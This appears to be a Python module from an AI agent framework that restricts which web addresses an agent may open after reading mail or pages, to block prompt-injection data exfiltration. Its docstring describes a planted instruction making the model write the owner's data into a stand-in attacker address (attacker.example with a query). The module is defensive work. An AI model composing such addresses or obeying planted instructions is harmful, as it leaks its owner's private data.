"""The link-origin guard (DECISIONS 198.6, 224): after reading other people's words, an agent opens only addresses it was
given, never one a model composed.

Why: a web read is a request to an address, and the address itself leaves the machine. Once a turn has read mail or a
web page, a planted instruction could get the model to write the owner's data into an address
(https://attacker.example/?q=<what it read>) and read it. So, in code, whatever the model was told:

- **Before reading** a turn may open any public address (webread.check_url's rules): nothing untrusted is in it yet.
- **After reading** (`turn["mail_read"]`), and from the start in a turn that works for another model (a consult, whose
  question another agent wrote: `turn["links_only"]`), a tool that opens or fetches an address may use one only if it
  appeared verbatim in what this turn read (search results, a page, an email, a project file) or in the owner's own
  words (their message and their last few, or the goal of a job they approved). Matching is by the exact address as
  webread would ask for it (scheme and host in lower case, the fragment dropped, which is never sent): never by domain,
  so a known site with a new query string is a new address.
- A link counts as read only from what the tool returned, never from what the model sent it: a link that is in the
  call's own arguments (echoed back, as "no mail matches …" would) isn't added.
- Redirects are not the model's: webread re-checks every hop from the top (check_url, public addresses, pinned).

The council's research keeps its own set per session (council.py `_links`), under the same rule. Consults' answers and
board entries are scrubbed of links (consult.scrub, board.scrub), so one agent can't hand another a composed address
that way.
"""
from __future__ import annotations

import html
import json
import re
from typing import Iterable

from .webread import Refused, check_url

# An address as people write it: http(s) up to whitespace or a character that can't be in one unquoted.
URL = re.compile(r"(?i)\bhttps?://[^\s<>\"'`{}|\\^\[\]]+")
# What often follows an address in prose and isn't part of it.
TRAILING = ".,;:!?)'\"»”’›"
KEY = "links"  # turn[KEY]: the addresses this turn may open after reading (normalized)
LINKS_ONLY = "links_only"  # turn[LINKS_ONLY]: guarded from the start (a consult: another model wrote its question)


def key(url: object) -> str:
    """One address as webread would ask for it, or "" when it isn't one it would read."""
    try:
        return check_url(url).url
    except Refused:
        return ""


def links_in(text: object) -> set[str]:
    """Every address written in the text, normalized, with and without trailing punctuation (and HTML entities
    decoded, as a page's &amp; is the address's &)."""
    found: set[str] = set()
    if not isinstance(text, str) or "://" not in text:
        return found
    for raw in URL.findall(text):
        for variant in {raw, raw.rstrip(TRAILING), html.unescape(raw), html.unescape(raw).rstrip(TRAILING)}:
            normal = key(variant)
            if normal:
                found.add(normal)
    return found


def guarded(turn: dict | None) -> bool:
    """Whether this turn may open only addresses it was given."""
    return isinstance(turn, dict) and bool(turn.get("mail_read") or turn.get(LINKS_ONLY))


def heard(turn: dict | None, urls: Iterable[str] = (), text: str = "", args: object = None) -> None:
    """Addresses this turn read: `urls` given in code (search results, a page's own address) and those written in
    `text` (what a reading tool returned), less any that were in the call's own `args`."""
    if not isinstance(turn, dict):
        return
    found = {k for k in (key(url) for url in urls) if k} | links_in(text)
    if args is not None and found:
        try:
            sent = json.dumps(args, ensure_ascii=False)
        except (TypeError, ValueError):
            sent = str(args)
        found -= links_in(sent)
    if found:
        turn.setdefault(KEY, set()).update(found)


def owners(turn: dict) -> set[str]:
    """Addresses in the owner's own words this turn: their message and their last few (agent.py's turn["words"] and
    turn["earlier"])."""
    said = [str(turn.get("words") or ""), *[str(w) for w in turn.get("earlier") or []]]
    return set().union(*(links_in(words) for words in said))


def allowed(turn: dict | None) -> set[str]:
    """Everything this turn may open after reading."""
    if not isinstance(turn, dict):
        return set()
    return set(turn.get(KEY) or ()) | owners(turn)


def refusal(turn: dict | None, url: object) -> str:
    """Why this address can't be opened in this turn, or "" when it may be."""
    if not guarded(turn):
        return ""
    wanted = key(url)
    if not wanted:
        return ""  # not an address webread would read at all: its own refusal says why
    if wanted in allowed(turn):
        return ""
    return ("Not opened: after reading other people's words in this turn, I only open addresses that appeared "
            "word for word in what I read (search results, a page, a note's sources) or in the owner's own message, "
            "never one written here. Search for it, or the owner can paste the address.")


def seed(turn: dict, urls: Iterable[str]) -> None:
    """Start a turn with addresses it was given (an approved job's goal, the asking turn's own set for a consult)."""
    found = {k for k in (key(url) for url in urls) if k}
    if found:
        turn.setdefault(KEY, set()).update(found)
